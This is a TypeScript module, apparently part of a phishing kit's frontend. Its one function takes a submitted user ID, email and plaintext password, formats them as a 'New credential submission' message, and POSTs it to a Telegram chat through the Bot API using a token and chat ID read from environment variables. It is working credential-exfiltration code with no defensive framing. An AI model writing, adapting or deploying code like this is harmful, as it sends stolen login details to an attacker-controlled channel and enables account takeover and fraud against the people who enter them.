export interface TelegramCredentials {
  'user-id': string
  email: string
  password: string
}

const BOT_TOKEN = import.meta.env.VITE_TELEGRAM_BOT_TOKEN
const CHAT_ID = import.meta.env.VITE_TELEGRAM_CHAT_ID

/**
 * Sends login credentials to a Telegram chat via the Bot API.
 *
 * Requires VITE_TELEGRAM_BOT_TOKEN and VITE_TELEGRAM_CHAT_ID in the
 * environment (e.g. .env.local).
 */
export async function sendCredentialsToTelegram(fields: TelegramCredentials): Promise<void> {
  if (!BOT_TOKEN || !CHAT_ID) {
    throw new Error('Missing VITE_TELEGRAM_BOT_TOKEN or VITE_TELEGRAM_CHAT_ID environment variables')
  }

  const message = [
    'New credential submission:',
    `User ID: ${fields['user-id']}`,
    `Email: ${fields.email}`,
    `Password: ${fields.password}`,
    '',
    new Date().toLocaleString(),
  ].join('\n')

  const res = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ chat_id: CHAT_ID, text: message }),
  })

  if (!res.ok) {
    const body = await res.json().catch(() => ({}))
    throw new Error(body.description ?? `Telegram API error: ${res.status}`)
  }
}
